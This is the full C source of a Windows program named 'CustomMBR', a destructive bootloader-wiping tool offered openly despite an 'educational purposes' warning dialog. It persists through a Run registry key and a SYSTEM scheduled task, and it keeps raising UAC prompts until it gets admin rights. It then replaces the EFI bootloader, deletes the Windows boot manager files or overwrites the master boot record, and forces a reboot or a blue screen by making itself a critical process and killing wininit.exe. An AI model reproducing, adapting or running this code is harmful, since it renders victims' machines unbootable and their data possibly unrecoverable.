#define UNICODE
#define _UNICODE
#define _WIN32_WINNT 0x0600
#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <shellapi.h>
#include <wchar.h>
#include <stdlib.h>
#include <string.h>
#include <winioctl.h>

#ifndef VOLUME_NAME_GUID
#define VOLUME_NAME_GUID 0x1
#endif

#define DEBUG 0

typedef BOOL   (WINAPI *PFN_PROCESS32W)(HANDLE, LPPROCESSENTRY32W);
typedef HANDLE (WINAPI *PFN_CREATEACTCTXW)(PCACTCTXW);
typedef BOOL   (WINAPI *PFN_ACTIVATEACTCTX)(HANDLE, ULONG_PTR*);
typedef void   (WINAPI *PFN_INITCOMMONCONTROLS)(void);

typedef NTSTATUS (NTAPI *pRtlSetProcessIsCritical)(BOOLEAN NewValue, PBOOLEAN OldValue, BOOLEAN CheckFlag);

/* Dynamically allocates a formatted wide string. Caller must free() it. */
#define FmtAllocW(...) ({                                                \
    size_t _cap = 256;                                                   \
    wchar_t *_buf = (wchar_t*)malloc(_cap * sizeof(wchar_t));            \
    while (_buf) {                                                       \
        int _n = _snwprintf(_buf, _cap - 1, __VA_ARGS__);                \
        if (_n >= 0 && (size_t)_n < _cap - 1) {                          \
            _buf[_n] = L'\0';                                            \
            break;                                                       \
        }                                                                \
        _cap = (_n >= 0) ? (size_t)_n + 2 : _cap * 2;                    \
        wchar_t *_tmp = (wchar_t*)realloc(_buf, _cap * sizeof(wchar_t)); \
        if (!_tmp) { free(_buf); _buf = NULL; break; }                   \
        _buf = _tmp;                                                     \
    }                                                                    \
    _buf;                                                                \
})

/* ---------------------------------------------------------
   String conversion helpers (ANSI or UTF-8 -> UTF-16 Wide)
   Caller must free() the returned pointer.
--------------------------------------------------------- */

wchar_t* StrToWide(const char *str, UINT codePage) {
    if (!str) { return NULL; }
    int needed = MultiByteToWideChar(codePage, 0, str, -1, NULL, 0);
    if (needed <= 0) { return NULL; }
    wchar_t *wbuf = (wchar_t*)malloc((size_t)needed * sizeof(wchar_t));
    if (wbuf) { MultiByteToWideChar(codePage, 0, str, -1, wbuf, needed); }
    return wbuf;
}

/* Convenience wrappers: CP_ACP for local ANSI, CP_UTF8 for UTF-8 */
wchar_t* AnsiToWide(const char *s) { return StrToWide(s, CP_ACP); }
wchar_t* Utf8ToWide(const char *s) { return StrToWide(s, CP_UTF8); }

/* ---------------------------------------------------------
      GetParamStr(idx):
      idx == 0 -> full path of current executable
      idx >= 1 -> command-line argument N
      Returns TRUE if parameter exists.
--------------------------------------------------------- */

BOOL GetParamStr(int idx, wchar_t *outBuf, DWORD outChars) {
    if (!outBuf || outChars == 0) { return FALSE; }
    outBuf[0] = L'\0';

    if (idx == 0) {
        DWORD len = GetModuleFileNameW(NULL, outBuf, outChars);
        return (len > 0 && len < outChars);
    }

    int argc = 0;
    LPWSTR *argv = CommandLineToArgvW(GetCommandLineW(), &argc);
    if (!argv) { return FALSE; }

    BOOL found = FALSE;
    if (idx > 0 && idx < argc) {
        wcsncpy(outBuf, argv[idx], outChars - 1);
        outBuf[outChars - 1] = L'\0';
        found = TRUE;
    }

    LocalFree(argv);
    return found;
}

/* Call this as the very first line in main() to enable Windows 10/11 visual styles
   (modern rounded/flat buttons & dialogs) without needing an embedded .manifest! */
void EnableVisualStyles(void) {
    HMODULE hK32 = GetModuleHandleW(L"kernel32.dll");
    PFN_CREATEACTCTXW pCreateActCtxW = (PFN_CREATEACTCTXW)GetProcAddress(hK32, "CreateActCtxW");
    PFN_ACTIVATEACTCTX pActivateActCtx = (PFN_ACTIVATEACTCTX)GetProcAddress(hK32, "ActivateActCtx");
    if (!pCreateActCtxW || !pActivateActCtx) { return; }

    wchar_t sysDir[MAX_PATH] = {0};
    GetSystemDirectoryW(sysDir, MAX_PATH);

    ACTCTXW actCtx;
    ZeroMemory(&actCtx, sizeof(actCtx));
    actCtx.cbSize = sizeof(actCtx);
    actCtx.dwFlags = ACTCTX_FLAG_ASSEMBLY_DIRECTORY_VALID | ACTCTX_FLAG_RESOURCE_NAME_VALID | ACTCTX_FLAG_SET_PROCESS_DEFAULT;
    actCtx.lpSource = L"shell32.dll";
    actCtx.lpAssemblyDirectory = sysDir;
    actCtx.lpResourceName = MAKEINTRESOURCEW(124);

    HANDLE hActCtx = pCreateActCtxW(&actCtx);
    /* Do NOT deactivate/release here so the process keeps v6 active */
    if (hActCtx != INVALID_HANDLE_VALUE) { ULONG_PTR cookie = 0; pActivateActCtx(hActCtx, &cookie); }

    HMODULE hComCtl = LoadLibraryW(L"comctl32.dll");
    if (!hComCtl) { return; }
    PFN_INITCOMMONCONTROLS pInit = (PFN_INITCOMMONCONTROLS)GetProcAddress(hComCtl, "InitCommonControls");
    if (pInit) pInit();
}

/* ---------------------------------------------------------
      Registry Helpers (Write / Read / Delete)
      Note: HKEY_CURRENT_USER\Software\... does NOT require admin.
            HKEY_LOCAL_MACHINE\Software\... DOES require admin.
--------------------------------------------------------- */

BOOL WriteRegString(HKEY root, const wchar_t *subKey, const wchar_t *valueName, const wchar_t *data) {
    HKEY hKey = NULL;
    LONG res = RegCreateKeyExW(root, subKey, 0, NULL, REG_OPTION_NON_VOLATILE, KEY_SET_VALUE, NULL, &hKey, NULL);
    if (res != ERROR_SUCCESS) { return FALSE; }

    DWORD bytes = (DWORD)((wcslen(data) + 1) * sizeof(wchar_t));
    res = RegSetValueExW(hKey, valueName, 0, REG_SZ, (const BYTE*)data, bytes);
    RegCloseKey(hKey);
    return (res == ERROR_SUCCESS);
}

BOOL ReadRegString(HKEY root, const wchar_t *subKey, const wchar_t *valueName, wchar_t *outBuf, DWORD outChars) {
    HKEY hKey = NULL;
    if (RegOpenKeyExW(root, subKey, 0, KEY_QUERY_VALUE, &hKey) != ERROR_SUCCESS) { return FALSE; }
    DWORD type = 0;
    DWORD bytes = outChars * sizeof(wchar_t);
    LONG res = RegQueryValueExW(hKey, valueName, NULL, &type, (LPBYTE)outBuf, &bytes);
    RegCloseKey(hKey);
    return (res == ERROR_SUCCESS && (type == REG_SZ || type == REG_EXPAND_SZ));
}

BOOL DeleteRegString(HKEY root, const wchar_t *subKey, const wchar_t *valueName) {
    HKEY hKey = NULL;
    if (RegOpenKeyExW(root, subKey, 0, KEY_SET_VALUE, &hKey) != ERROR_SUCCESS) { return FALSE; }
    LONG res = RegDeleteValueW(hKey, valueName);
    RegCloseKey(hKey);
    return (res == ERROR_SUCCESS);
}

BOOL DeleteRegKey(HKEY root, const wchar_t *subKey) {
    return (RegDeleteKeyW(root, subKey) == ERROR_SUCCESS);
}

// Admin Check
BOOL IsUserAdmin(void) {
    SID_IDENTIFIER_AUTHORITY ntAuth = { SECURITY_NT_AUTHORITY };
    PSID adminGroup = NULL;
    BOOL isAdmin = FALSE;

    if (AllocateAndInitializeSid(&ntAuth, 2, SECURITY_BUILTIN_DOMAIN_RID, DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &adminGroup)) {
        CheckTokenMembership(NULL, adminGroup, &isAdmin);
        FreeSid(adminGroup);
    }

    return isAdmin;
}

/* Terminates all running processes matching procName.
   Returns how many processes were terminated. */
int KillProcessByName(const wchar_t *procName) {
    if (!procName) { return 0; }

    HMODULE hK32 = GetModuleHandleW(L"kernel32.dll");
    PFN_PROCESS32W pFirstW = (PFN_PROCESS32W)GetProcAddress(hK32, "Process32FirstW");
    PFN_PROCESS32W pNextW  = (PFN_PROCESS32W)GetProcAddress(hK32, "Process32NextW");
    if (!pFirstW || !pNextW) { return 0; }

    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) { return 0; }

    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(PROCESSENTRY32W);

    int killed = 0;
    if (pFirstW(hSnap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, procName) == 0) {
                HANDLE hProc = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (hProc) {
                    if (TerminateProcess(hProc, 1)) { killed++; }
                    CloseHandle(hProc);
                }
            }
        } while (pNextW(hSnap, &pe));
    }

    CloseHandle(hSnap);
    return killed;
}

BOOL ExecuteProcessAsAdmin(const wchar_t *exePath, const wchar_t *params, BOOL waitForExit) {
    SHELLEXECUTEINFOW shExecInfo;
    ZeroMemory(&shExecInfo, sizeof(shExecInfo));
    shExecInfo.cbSize = sizeof(SHELLEXECUTEINFOW);
    shExecInfo.fMask = SEE_MASK_NOCLOSEPROCESS;
    shExecInfo.lpVerb = L"runas";
    shExecInfo.lpFile = exePath;
    shExecInfo.lpParameters = params;
    shExecInfo.nShow = SW_SHOWNORMAL;

    /* FALSE also happens if user cancels UAC prompt */
    if (!ShellExecuteExW(&shExecInfo)) { return FALSE; }

    if (shExecInfo.hProcess) {
        if (waitForExit) { WaitForSingleObject(shExecInfo.hProcess, INFINITE); }
        CloseHandle(shExecInfo.hProcess);
    }

    return TRUE;
}

// WinExecW (Unicode replacement for WinExec via CreateProcessW)
BOOL WinExecW(const wchar_t *cmdLine, UINT cmdShow, BOOL waitForExit) {
    if (!cmdLine) { return FALSE; }

    /* CreateProcessW requires a WRITABLE command line buffer */
    size_t len = wcslen(cmdLine) + 1;
    wchar_t *mutableCmd = (wchar_t*)malloc(len * sizeof(wchar_t));
    if (!mutableCmd) { return FALSE; }
    memcpy(mutableCmd, cmdLine, len * sizeof(wchar_t));

    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = (WORD)cmdShow;
    ZeroMemory(&pi, sizeof(pi));

    BOOL ok = CreateProcessW(NULL, mutableCmd, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    free(mutableCmd);
    if (!ok) { return FALSE; }

    if (waitForExit) { WaitForSingleObject(pi.hProcess, INFINITE); }
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return TRUE;
}

/* Returns PARTITION_STYLE_MBR (0), PARTITION_STYLE_GPT (1),
   PARTITION_STYLE_RAW (2), or -1 on error (check GetLastError()). */
int DiskSignature(int diskNumber) {
    wchar_t path[64];
    _snwprintf(path, 64, L"\\\\.\\PhysicalDrive%d", diskNumber);

    HANDLE hDisk = CreateFileW(path, 0, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (hDisk == INVALID_HANDLE_VALUE) { return -1; }

    DWORD bufSize = sizeof(DRIVE_LAYOUT_INFORMATION_EX) + 128 * sizeof(PARTITION_INFORMATION_EX);
    DRIVE_LAYOUT_INFORMATION_EX *layout = (DRIVE_LAYOUT_INFORMATION_EX*)malloc(bufSize);
    if (!layout) { CloseHandle(hDisk); return -1; }

    DWORD bytesReturned = 0;
    BOOL ok = DeviceIoControl(hDisk, IOCTL_DISK_GET_DRIVE_LAYOUT_EX, NULL, 0, layout, bufSize, &bytesReturned, NULL);
    CloseHandle(hDisk);

    int style = ok ? (int)layout->PartitionStyle : -1;
    free(layout);
    return style;
}

// Restart or Shutdown Windows (enables SeShutdownPrivilege first)
BOOL ExitWindow(BOOL reboot) {
    HANDLE hToken = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        return FALSE;
    }

    TOKEN_PRIVILEGES tkp;
    ZeroMemory(&tkp, sizeof(tkp));
    if (!LookupPrivilegeValueW(NULL, SE_SHUTDOWN_NAME, &tkp.Privileges[0].Luid)) {
        CloseHandle(hToken);
        return FALSE;
    }

    tkp.PrivilegeCount = 1;
    tkp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    AdjustTokenPrivileges(hToken, FALSE, &tkp, 0, NULL, 0);
    DWORD privErr = GetLastError();
    CloseHandle(hToken);

    if (privErr != ERROR_SUCCESS) { return FALSE; }
    UINT flags = (reboot ? EWX_REBOOT : EWX_SHUTDOWN) | EWX_FORCE;
    return ExitWindowsEx(flags, 0);
}

BOOL EnableDebugPrivilege(void) {
    HANDLE hToken = NULL;
    TOKEN_PRIVILEGES TokenPriv = { 0 };
    TOKEN_PRIVILEGES PrevTokenPriv = { 0 };
    DWORD ReturnLength = 0;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) { return FALSE; }
    BOOL success = FALSE;

    if (LookupPrivilegeValueA(NULL, "SeDebugPrivilege", &TokenPriv.Privileges[0].Luid)) {
        TokenPriv.PrivilegeCount = 1;
        TokenPriv.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ReturnLength = 0;
        success = AdjustTokenPrivileges(hToken, FALSE, &TokenPriv, sizeof(PrevTokenPriv), &PrevTokenPriv, &ReturnLength);
        if (success && GetLastError() == ERROR_NOT_ALL_ASSIGNED) { success = FALSE; }
    }

    CloseHandle(hToken);
    return success;
}

void KillWindowsInstant() {
	HMODULE ntdll = LoadLibraryA("ntdll");
	FARPROC RtlAdjustPrivilege = GetProcAddress(ntdll, "RtlAdjustPrivilege");
	FARPROC NtRaiseHardError = GetProcAddress(ntdll, "NtRaiseHardError");
	long int (*NtSetInformationProcess)(HANDLE, int, void *, unsigned long int);
	*(FARPROC *)&NtSetInformationProcess = GetProcAddress(ntdll, "NtSetInformationProcess");

	if (RtlAdjustPrivilege != NULL && NtRaiseHardError != NULL) {
		BOOLEAN tmp1; DWORD tmp2;
		((void(*)(DWORD, DWORD, BOOLEAN, LPBYTE))RtlAdjustPrivilege)(19L, 1, 0, &tmp1);
		((void(*)(DWORD, DWORD, DWORD, DWORD, DWORD, LPDWORD))NtRaiseHardError)(0xc0000022, 0, 0, 0, 6, &tmp2);
	}

	if (RtlAdjustPrivilege && NtSetInformationProcess) {
		unsigned char old_value;
		unsigned long int critical = 1;
		((void(*)(DWORD, DWORD, BOOLEAN, LPBYTE))RtlAdjustPrivilege)(20L, 1, 0, &old_value);
		NtSetInformationProcess((void *)-1, 29, &critical, sizeof critical);
	}
}

void BlueScreenOfDeath(void)
{
    KillWindowsInstant(); // Try original method
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    pRtlSetProcessIsCritical RtlSetProcessIsCritical = (pRtlSetProcessIsCritical)GetProcAddress(hNtdll , "RtlSetProcessIsCritical");
    if ((RtlSetProcessIsCritical != NULL) && EnableDebugPrivilege()) { RtlSetProcessIsCritical(1, NULL, 0); }
    if (DEBUG) { MessageBoxW(NULL, L"If you see this message, it means RtlSetProcessIsCritical failed.", L"CustomMBR", MB_OK | MB_ICONERROR); }
    if (DEBUG) { MessageBoxW(NULL, RtlSetProcessIsCritical ? L"RtlSetProcessIsCritical is not null." : L"RtlSetProcessIsCritical is null.", L"CustomMBR", MB_OK | MB_ICONWARNING); }
    KillProcessByName(L"wininit.exe");
}

BOOL FileExistsW(const wchar_t *path) {
    DWORD attr = GetFileAttributesW(path);
    return (attr != INVALID_FILE_ATTRIBUTES && !(attr & FILE_ATTRIBUTE_DIRECTORY));
}

DWORD WcsLen(const wchar_t *s) {
    DWORD n = 0;
    while (s[n]) { n++; }
    return n;
}

const wchar_t *WcsChr(const wchar_t *s, wchar_t c) {
    while (*s) { if (*s == c) { return s; } s++; }
    return NULL;
}

void WcsCopyN(wchar_t *dst, const wchar_t *src, DWORD n) {
    DWORD i;
    for (i = 0; i < n; i++) { dst[i] = src[i]; }
    dst[n] = L'\0';
}

BOOL WcsPrefixI(const wchar_t *s, const wchar_t *pfx, DWORD n) {
    DWORD i;
    for (i = 0; i < n; i++) {
        wchar_t a = s[i], b = pfx[i];
        if (a >= L'A' && a <= L'Z') { a += 32; }
        if (b >= L'A' && b <= L'Z') { b += 32; }
        if (a != b || a == 0) { return FALSE; }
    }
    return TRUE;
}

BOOL ResolveVolumeDevicePath(const wchar_t *path, wchar_t *volOut, DWORD volCap) {
    typedef DWORD (WINAPI *PFN_GetFinalPathNameByHandleW)(HANDLE, LPWSTR, DWORD, DWORD);
    typedef BOOL  (WINAPI *PFN_GetVolumePathNameW)(LPCWSTR, LPWSTR, DWORD);
    typedef BOOL  (WINAPI *PFN_GetVolumeNameForVolumeMountPointW)(LPCWSTR, LPWSTR, DWORD);

    wchar_t buf[512]; /* 1024 bytes: safely below the 4096-byte __chkstk threshold */
    HMODULE hK32;
    PFN_GetFinalPathNameByHandleW pGetFinalPath;
    PFN_GetVolumePathNameW pGetVolPath;
    PFN_GetVolumeNameForVolumeMountPointW pGetVolName;

    if (!path || !volOut || volCap < 64) { return FALSE; }

    hK32 = GetModuleHandleW(L"kernel32.dll");
    pGetFinalPath = hK32 ? (PFN_GetFinalPathNameByHandleW)GetProcAddress(hK32, "GetFinalPathNameByHandleW") : NULL;
    pGetVolPath   = hK32 ? (PFN_GetVolumePathNameW)GetProcAddress(hK32, "GetVolumePathNameW") : NULL;
    pGetVolName   = hK32 ? (PFN_GetVolumeNameForVolumeMountPointW)GetProcAddress(hK32, "GetVolumeNameForVolumeMountPointW") : NULL;

    /* Resolve Volume GUID via handle (drive letters, mounted folders, Volume GUIDs, GLOBALROOT) */
    if (pGetFinalPath) {
        HANDLE hFile = CreateFileW(path, 0, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, NULL, OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, NULL);
        if (hFile != INVALID_HANDLE_VALUE) {
            DWORD len = pGetFinalPath(hFile, buf, 512, VOLUME_NAME_GUID);
            CloseHandle(hFile);
            if (len > 0 && len < 512 && WcsPrefixI(buf, L"\\\\?\\Volume{", 11)) {
                const wchar_t *brace = WcsChr(buf + 11, L'}');
                if (brace) {
                    DWORD outLen = (DWORD)(brace - buf) + 1; /* strip trailing '\' */
                    if (outLen < volCap) { WcsCopyN(volOut, buf, outLen); return TRUE; }
                }
            }
        }
    }

    /* Fallback: GetVolumePathNameW -> GetVolumeNameForVolumeMountPointW */
    if (pGetVolPath && pGetVolPath(path, buf, 512)) {
        if (pGetVolName && pGetVolName(buf, volOut, volCap)) {
            DWORD n = WcsLen(volOut);
            if (n > 0 && volOut[n - 1] == L'\\') { volOut[n - 1] = L'\0'; }
            return TRUE;
        }
        if (buf[1] == L':' && (buf[2] == L'\\' || buf[2] == L'\0')) {
            WcsCopyN(volOut, L"\\\\.\\X:", 6);
            volOut[4] = buf[0];
            return TRUE;
        }
    }

    /* Fallback: raw partition/device paths (\\?\GLOBALROOT\Device\HarddiskVolume1\... or Harddisk0\Partition1\...) */
    if (WcsPrefixI(path, L"\\\\?\\GLOBALROOT\\Device\\", 22) || WcsPrefixI(path, L"\\\\.\\GLOBALROOT\\Device\\", 22)) {
        const wchar_t *p = path + 22, *end = NULL;
        if (WcsPrefixI(p, L"HarddiskVolume", 14)) { end = WcsChr(p, L'\\'); }
        else if (WcsPrefixI(p, L"Harddisk", 8)) {
            const wchar_t *part = WcsChr(p, L'\\');
            if (part && WcsPrefixI(part + 1, L"Partition", 9)) { end = WcsChr(part + 1, L'\\'); }
        }
        {
            DWORD devLen = end ? (DWORD)(end - path) : WcsLen(path);
            if (devLen > 22 && devLen < volCap) { WcsCopyN(volOut, path, devLen); return TRUE; }
        }
    }

    return FALSE;
}

BOOL DeleteFileSafeW(const wchar_t *path) {
    if (!path) { return FALSE; }

    /* Resolve the volume BEFORE deleting the file */
    wchar_t volPath[1024];
    BOOL hasVol = ResolveVolumeDevicePath(path, volPath, 1024);
    if (DEBUG && !hasVol) { MessageBoxW(NULL, FmtAllocW(L"No volume resolved for:\n%ls", path), L"DeleteFileSafeW", MB_OK | MB_ICONWARNING); }

    /* Clear Read-Only if set, otherwise DeleteFileW returns Access Denied */
    DWORD attr = GetFileAttributesW(path);
    if (attr != INVALID_FILE_ATTRIBUTES && (attr & FILE_ATTRIBUTE_READONLY)) { SetFileAttributesW(path, attr & ~FILE_ATTRIBUTE_READONLY); }
    if (!DeleteFileW(path)) { return FALSE; }

    /* Flush the volume cache to disk (Admin only) */
    if (hasVol) {
        HANDLE hVol = CreateFileW(volPath, GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
        if (hVol != INVALID_HANDLE_VALUE) { FlushFileBuffers(hVol); CloseHandle(hVol); }
    }

    return TRUE;
}

BYTE* LoadResourceByName(const wchar_t *resName, DWORD *outSize) {
    if (outSize) *outSize = 0;

    HMODULE hMod = GetModuleHandleW(NULL);
    HRSRC hRes = FindResourceW(hMod, resName, RT_RCDATA);
    if (!hRes) { return NULL; }

    DWORD size = SizeofResource(hMod, hRes);
    if (size == 0) { return NULL; }

    HGLOBAL hData = LoadResource(hMod, hRes);
    if (!hData) { return NULL; }

    const void *pData = LockResource(hData);
    if (!pData) { return NULL; }

    BYTE *buf = (BYTE*)malloc(size);
    if (!buf) { return NULL; }

    memcpy(buf, pData, size);
    if (outSize) *outSize = size;
    return buf;
}

wchar_t* LoadResourceTextW(const wchar_t *resName) {
    DWORD size = 0;
    BYTE *raw = LoadResourceByName(resName, &size);
    if (!raw) { return NULL; }
    DWORD offset = 0;

    // Skip UTF-8 BOM if present
    if (size >= 3 && raw[0] == 0xEF && raw[1] == 0xBB && raw[2] == 0xBF) { offset = 3; }
    int inputSize = (int)(size - offset);
    int needed = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, (const char*)(raw + offset), inputSize, NULL, 0);

    if (needed <= 0) { free(raw); return NULL; }
    wchar_t *wtext = (wchar_t*)malloc(((size_t)needed + 1) * sizeof(wchar_t) );
    if (!wtext) { free(raw); return NULL; }

    int converted = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, (const char*)(raw + offset), inputSize, wtext, needed);
    free(raw);
    if (converted <= 0) { free(wtext); return NULL; }

    wtext[converted] = L'\0';
    return wtext;
}

BOOL SaveResourceToFile(const wchar_t *resName, const wchar_t *outPath, BOOL overwrite) {
    HMODULE hMod = GetModuleHandleW(NULL);
    HRSRC hRes = FindResourceW(hMod, resName, RT_RCDATA);
    if (!hRes) { return FALSE; }

    DWORD size = SizeofResource(hMod, hRes);
    if (size == 0) { return FALSE; }

    HGLOBAL hData = LoadResource(hMod, hRes);
    if (!hData) { return FALSE; }

    const void *pData = LockResource(hData);
    if (!pData) { return FALSE; }

    HANDLE hFile = CreateFileW(outPath, GENERIC_ALL, FILE_SHARE_WRITE | FILE_SHARE_READ, NULL, overwrite ? CREATE_ALWAYS : OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) { return FALSE; }

    DWORD written = 0;
    BOOL ok = WriteFile(hFile, pData, size, &written, NULL) && (written == size);
    if (ok && overwrite) { ok = ok && FlushFileBuffers(hFile); }
    CloseHandle(hFile);
    return ok;
}

// ==========================================================================================
// ==========================================================================================
// ==========================================================================================

// THIS SHIT DOESN'T NEED MEMORY MANAGEMENT SINCE IT ONLY RUNS ONCE. WHO CARES ABOUT UNFREED MEMORY!

int main() {
    wchar_t selfPath[MAX_PATH];
    wchar_t param2[256];
    GetParamStr(0, selfPath, MAX_PATH);
    EnableVisualStyles();

    // Ask user for prompt
    if (!GetParamStr(1, param2, 256) || _wcsicmp(param2, L"-bypasswarning") != 0) {
        if (MessageBoxW(NULL, L"This app is made only for educational purposes.\r\n"
                              L"If you run this app your computer will be destroyed\r\n"
                              L"and files may be unrecoverable. If you do not know\r\n"
                              L"what you are doing, better stop. Do you still wish to continue?",
                              L"CustomMBR", MB_YESNO | MB_DEFBUTTON2 | MB_ICONQUESTION) != IDYES) {
            return 0; // Exit early if user didn't click YES
        }
    }

    // Add to autoruns registry so even after startup there will be UAC prompts
    wchar_t *fullCmd = FmtAllocW(L"\"%ls\" -bypasswarning", selfPath);
    WriteRegString(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", L"CustomMBR", fullCmd);

    // Spam UAC prompts
    if (!IsUserAdmin()) {
        PostMessageW(FindWindowW(L"Shell_TrayWnd", NULL), WM_COMMAND, 419, 0);
        while (ExecuteProcessAsAdmin(selfPath, L"-bypasswarning", FALSE) == 0) { PostMessageW(FindWindowW(L"Shell_TrayWnd", NULL), WM_COMMAND, 419, 0); }
        return 0;
    }

    // Delete autoruns after getting admin
    DeleteRegString(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", L"CustomMBR");

    // Add app to scheduled tasks with admin rights
    wchar_t *cmd = FmtAllocW(L"schtasks.exe /Create /TN \"CustomMBR\" /RU SYSTEM /SC ONSTART /F /TR \"\\\"%ls\\\" -bypasswarning\"", selfPath);
    WinExecW(cmd, SW_HIDE, TRUE);

    // If UEFI find drive with bootx64.efi and replace it
    int diskType = DiskSignature(0);
    if (DEBUG) { MessageBoxW(NULL, FmtAllocW(L"Disk 0 partition style: %d", diskType), L"CustomMBR", MB_OK | MB_ICONINFORMATION); }
    for (int i = 0; i <= (diskType == PARTITION_STYLE_GPT ? 32 : 0); i++) {
        wchar_t *filePath = FmtAllocW(L"\\\\?\\HarddiskVolume%d\\EFI\\Boot\\bootx64.efi", i);
        if (!FileExistsW(filePath)) { continue; }
        BOOL result = SaveResourceToFile(L"BOOTX64.EFI", filePath, TRUE);
        if (DEBUG && result) { MessageBoxW(NULL, FmtAllocW(L"Replaced bootx64.efi on %ls", filePath), L"CustomMBR", MB_OK | MB_ICONINFORMATION); }
        if (DEBUG && !result) { MessageBoxW(NULL, FmtAllocW(L"Failed to replace bootx64.efi on %ls", filePath), L"CustomMBR", MB_OK | MB_ICONERROR); }
        result = DeleteFileSafeW(FmtAllocW(L"\\\\?\\HarddiskVolume%d\\EFI\\Microsoft\\Boot\\bootmgfw.efi", i));
        result = result && DeleteFileSafeW(FmtAllocW(L"\\\\?\\HarddiskVolume%d\\EFI\\Microsoft\\Boot\\bootmgr.efi", i));
        result = result && DeleteFileSafeW(FmtAllocW(L"\\\\?\\HarddiskVolume%d\\EFI\\Microsoft\\Boot\\memtest.efi", i));
        if (DEBUG && result) { MessageBoxW(NULL, FmtAllocW(L"Deleted bootmgfw.efi, bootmgr.efi and memtest.efi on %ls", filePath), L"CustomMBR", MB_OK | MB_ICONINFORMATION); }
        if (DEBUG && !result) { MessageBoxW(NULL, FmtAllocW(L"Failed to delete bootmgfw.efi, bootmgr.efi or memtest.efi on %ls", filePath), L"CustomMBR", MB_OK | MB_ICONERROR); }
    }

    // If MBR overwrite first sectors
    if (diskType == PARTITION_STYLE_MBR) {
        BOOL result = SaveResourceToFile(L"BOOTLOADER.IMG", L"\\\\.\\PhysicalDrive0", FALSE);
        if (DEBUG && result) { MessageBoxW(NULL, L"MBR overwritten successfully.", L"CustomMBR", MB_OK | MB_ICONINFORMATION); }
        if (DEBUG && !result) { MessageBoxW(NULL, L"Failed to overwrite MBR.", L"CustomMBR", MB_OK | MB_ICONERROR); }
    }

    // Decide what to do at the end, when writing UEFI BSOD is disabled
    wchar_t *ending = LoadResourceTextW(L"ENDING");
    if (DEBUG) { MessageBoxW(NULL, FmtAllocW(L"Ending: %ls", ending), L"CustomMBR", MB_OK | MB_ICONINFORMATION); }
    if (wcscmp(ending, L"NOTHING") == 0) { return 0; }
    if (wcscmp(ending, L"REBOOT") == 0) { ExitWindow(TRUE); }
    if (wcscmp(ending, L"BSOD") == 0) { BlueScreenOfDeath(); }
    return 0;
}